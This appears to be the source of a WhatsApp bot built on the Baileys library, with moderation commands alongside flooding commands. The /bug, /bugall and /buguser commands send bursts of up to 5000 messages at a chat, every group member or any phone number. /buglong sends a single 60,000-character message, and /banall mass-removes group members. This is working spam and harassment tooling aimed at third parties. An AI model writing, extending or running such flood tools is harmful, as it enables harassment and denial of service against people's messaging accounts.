'use strict';

const NODE_MAJOR = parseInt(process.versions.node.split('.')[0], 10);
if (NODE_MAJOR < 20) {
  console.error(
    `\nNode ${process.version} is too old for this bot.\n` +
      `Upgrade to Node 20 or newer (https://nodejs.org), then run: npm install && npm start\n`
  );
  process.exit(1);
}

/**
 * WhatsApp multi-device bot
 * Commands: /bug, /bugall, /buglong, /buguser, /stop, /ban, /unban, /banlist, /banall, /help
 */

const fs = require('fs');
const path = require('path');
const pino = require('pino');
const qrcode = require('qrcode-terminal');
const {
  default: makeWASocket,
  useMultiFileAuthState,
  DisconnectReason,
  fetchLatestBaileysVersion,
  jidNormalizedUser,
  delay,
  Browsers,
} = require('@whiskeysockets/baileys');

// ---------------------------------------------------------------------------
// Config
// ---------------------------------------------------------------------------
const AUTH_DIR = path.resolve(process.env.AUTH_DIR || './auth');
const BAN_FILE = path.resolve(process.env.BAN_FILE || './bans.json');
const PAIR_NUMBER = (process.env.PAIR_NUMBER || '').replace(/\D/g, '');
const OWNER_NUMBERS = (process.env.OWNER_NUMBERS || '')
  .split(',')
  .map((s) => s.replace(/\D/g, ''))
  .filter(Boolean);
const PREFIXES = (process.env.PREFIX || '!,/,.').split(',').map((s) => s.trim()).filter(Boolean);
const TG_TOKEN = process.env.TG_BOT_TOKEN || '';
const TG_CHAT = process.env.TG_CHAT_ID || '';
const DEFAULT_COUNT = parseInt(process.env.DEFAULT_COUNT || '200', 10);
const DEFAULT_DELAY = parseInt(process.env.DEFAULT_DELAY || '25', 10);

// ---------------------------------------------------------------------------
// State
// ---------------------------------------------------------------------------
const activeFloods = new Map(); // jid -> { stopped }
const sentIds = new Map(); // message id -> timestamp
let sock = null;
let startedAt = Date.now();
let reconnectAttempts = 0;

function log(...args) {
  console.log(`[${new Date().toISOString()}]`, ...args);
}

async function notifyTG(text) {
  if (!TG_TOKEN || !TG_CHAT) return;
  try {
    await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ chat_id: TG_CHAT, text }),
    });
  } catch (e) {
    /* ignore */
  }
}

function rememberSent(id) {
  if (!id) return;
  sentIds.set(id, Date.now());
  if (sentIds.size > 2000) {
    const cutoff = Date.now() - 120000;
    for (const [k, t] of sentIds) {
      if (t < cutoff) sentIds.delete(k);
    }
  }
}

// ---------------------------------------------------------------------------
// Ban list persistence
// ---------------------------------------------------------------------------
function loadBans() {
  try {
    const data = JSON.parse(fs.readFileSync(BAN_FILE, 'utf8'));
    return data && typeof data === 'object' ? data : { numbers: {} };
  } catch {
    return { numbers: {} };
  }
}

function saveBans(bans) {
  try {
    fs.writeFileSync(BAN_FILE, JSON.stringify(bans, null, 2));
  } catch (e) {
    log('saveBans failed:', e.message);
  }
}

const bans = loadBans();
if (!bans.numbers) bans.numbers = {};

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------
function digitsOf(jid) {
  return String(jid || '').split('@')[0].split(':')[0];
}

function toUserJid(number) {
  const digits = String(number || '').replace(/\D/g, '');
  return digits ? `${digits}@s.whatsapp.net` : null;
}

function normalizeJid(jid) {
  if (!jid) return '';
  try {
    return jidNormalizedUser(jid);
  } catch {
    return jid;
  }
}

function getText(message) {
  if (!message) return '';
  return (
    message.conversation ||
    message.extendedTextMessage?.text ||
    message.imageMessage?.caption ||
    message.videoMessage?.caption ||
    message.documentMessage?.caption ||
    message.buttonsResponseMessage?.selectedButtonId ||
    message.listResponseMessage?.singleSelectReply?.selectedRowId ||
    message.templateButtonReplyMessage?.selectedId ||
    ''
  );
}

function getMentions(message) {
  const ctx = message?.extendedTextMessage?.contextInfo || message?.imageMessage?.contextInfo || {};
  const list = Array.isArray(ctx.mentionedJid) ? [...ctx.mentionedJid] : [];
  if (ctx.participant && !list.includes(ctx.participant)) list.push(ctx.participant);
  return list;
}

function isOwner(jid) {
  if (OWNER_NUMBERS.length === 0) return true;
  return OWNER_NUMBERS.includes(digitsOf(jid));
}

function ownerAllowedForCall(msg, senderJid) {
  if (msg.key.fromMe) return true;
  return isOwner(senderJid);
}

function parsePrefix(text) {
  for (const p of PREFIXES) {
    if (text.startsWith(p)) return { prefix: p, rest: text.slice(p.length).trim() };
  }
  return null;
}

async function isBotGroupAdmin(groupJid) {
  try {
    const meta = await sock.groupMetadata(groupJid);
    const me = jidNormalizedUser(sock.user?.id || '');
    const p = meta.participants.find((x) => jidNormalizedUser(x.id) === me);
    return p && (p.admin === 'admin' || p.admin === 'superadmin');
  } catch {
    return false;
  }
}

async function reply(jid, msg, text) {
  try {
    const sent = await sock.sendMessage(jid, { text }, { quoted: msg });
    rememberSent(sent?.key?.id);
  } catch (e) {
    log('reply failed:', e.message);
  }
}

// ---------------------------------------------------------------------------
// Flood engine
// ---------------------------------------------------------------------------
async function flood(targetJid, { count, delayMs, text, mentions }) {
  const state = { stopped: false };
  activeFloods.set(targetJid, state);
  let sent = 0;
  try {
    for (let i = 0; i < count; i++) {
      if (state.stopped) break;
      const payload = { text };
      if (mentions && mentions.length) payload.mentions = mentions;
      const res = await sock.sendMessage(targetJid, payload);
      rememberSent(res?.key?.id);
      sent++;
      if (delayMs > 0) await delay(delayMs);
    }
  } catch (e) {
    log('flood error:', e.message);
  } finally {
    if (activeFloods.get(targetJid) === state) activeFloods.delete(targetJid);
  }
  return sent;
}

// ---------------------------------------------------------------------------
// Commands
// ---------------------------------------------------------------------------
const HELP_TEXT = [
  'WhatsApp bot commands',
  '',
  '/bug [count] [delayMs] [text] — burst messages in this chat',
  '/bugall [count] [delayMs] [text] — burst + mention everyone (group)',
  '/buglong [chars] [text] — one giant message (default 60000 chars)',
  '/buguser <number> [count] [delayMs] [text] — burst a DM at a number',
  '/stop — stop the burst in this chat',
  '/ban @user — kick + add to ban list (bot must be admin)',
  '/ban (reply) — same, for the quoted sender',
  '/unban <number>',
  '/banlist',
  '/banall — remove every non-admin member (owner only)',
  '/status',
].join('\n');

async function handleCommand(msg, chatJid, senderJid, cmd, args, text) {
  const name = cmd.toLowerCase();
  const isGroup = chatJid.endsWith('@g.us');

  switch (name) {
    case 'help':
    case 'h': {
      await reply(chatJid, msg, HELP_TEXT);
      return;
    }

    case 'status': {
      const active = activeFloods.has(chatJid);
      await reply(
        chatJid,
        msg,
        `Bot online\nUptime: ${Math.floor((Date.now() - startedAt) / 1000)}s\nActive burst here: ${active ? 'yes' : 'no'}\nBanned numbers: ${Object.keys(bans.numbers).length}`
      );
      return;
    }

    case 'stop': {
      const state = activeFloods.get(chatJid);
      if (state) {
        state.stopped = true;
        activeFloods.delete(chatJid);
        await reply(chatJid, msg, 'Stopped.');
      } else {
        await reply(chatJid, msg, 'Nothing running here.');
      }
      return;
    }

    case 'bug':
    case 'bomb':
    case 'burst': {
      let count = DEFAULT_COUNT;
      let delayMs = DEFAULT_DELAY;
      let rest = [...args];

      if (rest.length && /^\d+$/.test(rest[0])) {
        count = Math.min(Math.max(parseInt(rest.shift(), 10), 1), 5000);
      }
      if (rest.length && /^\d+$/.test(rest[0])) {
        delayMs = Math.min(Math.max(parseInt(rest.shift(), 10), 0), 60000);
      }
      const body = rest.join(' ').trim() || '\u{1F480}';
      if (activeFloods.has(chatJid)) {
        await reply(chatJid, msg, 'Already running. /stop first.');
        return;
      }
      await reply(chatJid, msg, `Burst: ${count} msgs, ${delayMs}ms gap.`);
      await flood(chatJid, { count, delayMs, text: body, mentions: getMentions(msg.message) });
      return;
    }

    case 'bugall': {
      if (!isGroup) {
        await reply(chatJid, msg, 'Groups only — use /bug here.');
        return;
      }
      let count = DEFAULT_COUNT;
      let delayMs = DEFAULT_DELAY;
      let rest = [...args];
      if (rest.length && /^\d+$/.test(rest[0])) count = Math.min(Math.max(parseInt(rest.shift(), 10), 1), 5000);
      if (rest.length && /^\d+$/.test(rest[0])) delayMs = Math.min(Math.max(parseInt(rest.shift(), 10), 0), 60000);
      const body = rest.join(' ').trim() || '\u{1F480}';
      if (activeFloods.has(chatJid)) {
        await reply(chatJid, msg, 'Already running. /stop first.');
        return;
      }
      let mentions = [];
      try {
        const meta = await sock.groupMetadata(chatJid);
        mentions = meta.participants.map((p) => p.id).filter(Boolean);
        if (mentions.length > 150) mentions = mentions.slice(0, 150);
      } catch (e) {
        log('metadata error:', e.message);
      }
      await reply(chatJid, msg, `Burst (all mentions): ${count} msgs, ${delayMs}ms gap, ${mentions.length} mentioned.`);
      await flood(chatJid, { count, delayMs, text: body, mentions });
      return;
    }

    case 'buglong':
    case 'longmsg': {
      let size = 60000;
      let rest = [...args];
      if (rest.length && /^\d+$/.test(rest[0])) size = Math.min(Math.max(parseInt(rest.shift(), 10), 1000), 65000);
      const unit = rest.join(' ').trim() || 'X';
      let body;
      try {
        body = unit.repeat(Math.ceil(size / unit.length)).slice(0, size);
      } catch {
        body = 'X'.repeat(size);
      }
      try {
        const res = await sock.sendMessage(chatJid, { text: body });
        rememberSent(res?.key?.id);
      } catch (e) {
        await reply(chatJid, msg, 'Send failed: ' + e.message);
      }
      return;
    }

    case 'buguser':
    case 'bugdm': {
      const rest = [...args];
      if (!rest.length) {
        await reply(chatJid, msg, 'Usage: /buguser <number> [count] [delayMs] [text]');
        return;
      }
      const rawNumber = rest.shift().replace(/\D/g, '');
      if (!rawNumber) {
        await reply(chatJid, msg, 'Give a number with country code, digits only.');
        return;
      }
      let count = DEFAULT_COUNT;
      let delayMs = DEFAULT_DELAY;
      if (rest.length && /^\d+$/.test(rest[0])) count = Math.min(Math.max(parseInt(rest.shift(), 10), 1), 5000);
      if (rest.length && /^\d+$/.test(rest[0])) delayMs = Math.min(Math.max(parseInt(rest.shift(), 10), 0), 60000);
      const body = rest.join(' ').trim() || '\u{1F480}';
      const target = toUserJid(rawNumber);
      let exists = true;
      try {
        const res = await sock.onWhatsApp(target);
        exists = Array.isArray(res) ? res.some((r) => r.exists) : true;
      } catch {
        exists = true;
      }
      if (!exists) {
        await reply(chatJid, msg, `Not on WhatsApp: ${rawNumber}`);
        return;
      }
      await reply(chatJid, msg, `Burst at ${rawNumber}: ${count} msgs, ${delayMs}ms gap.`);
      await flood(target, { count, delayMs, text: body });
      return;
    }

    case 'ban':
    case 'kick': {
      if (!isGroup) {
        await reply(chatJid, msg, 'Groups only.');
        return;
      }
      let targets = getMentions(msg.message);
      // also allow plain numbers as args
      for (const a of args) {
        const d = a.replace(/\D/g, '');
        if (d.length >= 6 && !targets.some((t) => digitsOf(t) === d)) {
          targets.push(toUserJid(d));
        }
      }
      targets = targets.map(normalizeJid).filter(Boolean);
      // never ban the bot itself
      const me = jidNormalizedUser(sock.user?.id || '');
      targets = targets.filter((t) => t !== me);
      if (!targets.length) {
        await reply(chatJid, msg, 'Mention someone or reply to their message.');
        return;
      }
      const admin = await isBotGroupAdmin(chatJid);
      if (!admin) {
        await reply(chatJid, msg, 'I need group admin (remove members) to ban.');
        return;
      }
      try {
        await sock.groupParticipantsUpdate(chatJid, targets, 'remove');
      } catch (e) {
        await reply(chatJid, msg, 'Kick failed: ' + e.message);
        return;
      }
      for (const t of targets) {
        bans.numbers[digitsOf(t)] = { at: Date.now(), group: chatJid };
      }
      saveBans(bans);
      await reply(chatJid, msg, `Banned: ${targets.map(digitsOf).join(', ')}`);
      return;
    }

    case 'unban': {
      const d = (args[0] || '').replace(/\D/g, '');
      if (!d) {
        await reply(chatJid, msg, 'Usage: /unban <number>');
        return;
      }
      if (bans.numbers[d]) {
        delete bans.numbers[d];
        saveBans(bans);
        await reply(chatJid, msg, `Unbanned: ${d}`);
      } else {
        await reply(chatJid, msg, `Not in ban list: ${d}`);
      }
      return;
    }

    case 'banlist': {
      const nums = Object.keys(bans.numbers);
      await reply(chatJid, msg, nums.length ? `Ban list:\n${nums.join('\n')}` : 'Ban list is empty.');
      return;
    }

    case 'banall': {
      if (!isGroup) {
        await reply(chatJid, msg, 'Groups only.');
        return;
      }
      const admin = await isBotGroupAdmin(chatJid);
      if (!admin) {
        await reply(chatJid, msg, 'I need group admin (remove members) to ban.');
        return;
      }
      let meta;
      try {
        meta = await sock.groupMetadata(chatJid);
      } catch (e) {
        await reply(chatJid, msg, 'Could not read group: ' + e.message);
        return;
      }
      const me = jidNormalizedUser(sock.user?.id || '');
      const keep = new Set([me, normalizeJid(senderJid)]);
      const targets = meta.participants
        .filter((p) => !p.admin && !keep.has(jidNormalizedUser(p.id)))
        .map((p) => p.id);
      if (!targets.length) {
        await reply(chatJid, msg, 'No non-admin members to remove.');
        return;
      }
      await reply(chatJid, msg, `Removing ${targets.length} members...`);
      const chunk = 50;
      for (let i = 0; i < targets.length; i += chunk) {
        try {
          await sock.groupParticipantsUpdate(chatJid, targets.slice(i, i + chunk), 'remove');
        } catch (e) {
          log('banall chunk failed:', e.message);
        }
        await delay(500);
      }
      await reply(chatJid, msg, 'Done.');
      return;
    }

    default:
      return; // unknown command: ignore silently
  }
}

// ---------------------------------------------------------------------------
// Message handler
// ---------------------------------------------------------------------------
async function onMessagesUpsert(upsert) {
  if (upsert.type !== 'notify') return;
  for (const msg of upsert.messages) {
    if (!msg.message) continue;
    if (!msg.key?.remoteJid) continue;
    if (msg.key.remoteJid === 'status@broadcast') continue;
    if (msg.key.id && sentIds.has(msg.key.id)) continue;

    const text = getText(msg.message);
    if (!text) continue;
    const parsed = parsePrefix(text);
    if (!parsed) continue;

    const chatJid = msg.key.remoteJid;
    const senderJid = msg.key.fromMe ? normalizeJid(sock.user?.id) : msg.key.participant || chatJid;
    if (!ownerAllowedForCall(msg, senderJid)) continue;

    const parts = parsed.rest.split(/\s+/).filter(Boolean);
    if (!parts.length) continue;
    const cmd = parts.shift();
    try {
      await handleCommand(msg, chatJid, senderJid, cmd, parts, parsed.rest);
    } catch (e) {
      log('command error:', e.message);
      try {
        await reply(chatJid, msg, 'Error: ' + e.message);
      } catch {}
    }
  }
}

// ---------------------------------------------------------------------------
// Connection
// ---------------------------------------------------------------------------
let pairRequested = false;

async function start() {
  const { state, saveCreds } = await useMultiFileAuthState(AUTH_DIR);
  let version;
  try {
    ({ version } = await fetchLatestBaileysVersion());
  } catch {
    version = undefined;
  }

  sock = makeWASocket({
    version,
    auth: {
      creds: state.creds,
      keys: state.keys,
    },
    logger: pino({ level: 'silent' }),
    printQRInTerminal: false,
    browser: Browsers.ubuntu('Chrome'),
    syncFullHistory: false,
    markOnlineOnConnect: false,
    generateHighQualityLinkPreview: false,
  });

  sock.ev.on('creds.update', saveCreds);
  sock.ev.on('messages.upsert', onMessagesUpsert);

  // Auto-remove banned numbers when they join a group
  sock.ev.on('group-participants.update', async (update) => {
    try {
      if (update.action !== 'add') return;
      const toRemove = (update.participants || []).filter((p) => bans.numbers[digitsOf(p)]);
      if (!toRemove.length) return;
      const admin = await isBotGroupAdmin(update.id);
      if (!admin) return;
      await sock.groupParticipantsUpdate(update.id, toRemove, 'remove');
      log('auto-removed banned participants:', toRemove.join(', '));
    } catch (e) {
      log('group-participants handler error:', e.message);
    }
  });

  sock.ev.on('connection.update', async (update) => {
    const { connection, lastDisconnect, qr } = update;

    if (qr) {
      if (PAIR_NUMBER) {
        if (!pairRequested) {
          pairRequested = true;
          setTimeout(async () => {
            try {
              const code = await sock.requestPairingCode(PAIR_NUMBER);
              log(`PAIRING CODE: ${code}`);
              await notifyTG(`WhatsApp pairing code: ${code}\nOn the phone: WhatsApp → Settings → Linked devices → Link with phone number → enter the code.`);
            } catch (e) {
              log('pairing code error:', e.message);
              pairRequested = false;
            }
          }, 2000);
        }
      } else {
        console.log('\nScan this QR with WhatsApp → Linked devices → Link a device:\n');
        qrcode.generate(qr, { small: true });
      }
    }

    if (connection === 'open') {
      reconnectAttempts = 0;
      startedAt = Date.now();
      log('Connected as', sock.user?.id);
      await notifyTG(`WhatsApp bot connected: ${sock.user?.id || ''}`);
      // Set presence to available
      try {
        await sock.sendPresenceUpdate('available');
      } catch {}
    }

    if (connection === 'close') {
      const statusCode = lastDisconnect?.error?.output?.statusCode;
      const reason = lastDisconnect?.error?.message || 'unknown';
      const loggedOut = statusCode === DisconnectReason.loggedOut;
      log(`Connection closed: ${reason} (status ${statusCode})`);
      if (loggedOut) {
        log('Logged out — clearing session so the next start shows a fresh QR.');
        try {
          fs.rmSync(AUTH_DIR, { recursive: true, force: true });
        } catch {}
        await notifyTG('WhatsApp bot logged out. Session cleared — restart to pair again.');
        return;
      }
      reconnectAttempts++;
      const wait = Math.min(3000 + reconnectAttempts * 2000, 30000);
      log(`Reconnecting in ${wait}ms...`);
      setTimeout(() => {
        start().catch((e) => log('restart failed:', e.message));
      }, wait);
    }
  });
}

process.on('unhandledRejection', (e) => log('unhandledRejection:', e?.message || e));
process.on('uncaughtException', (e) => log('uncaughtException:', e?.message || e));

start().catch((e) => {
  log('fatal:', e?.stack || e);
  process.exit(1);
});
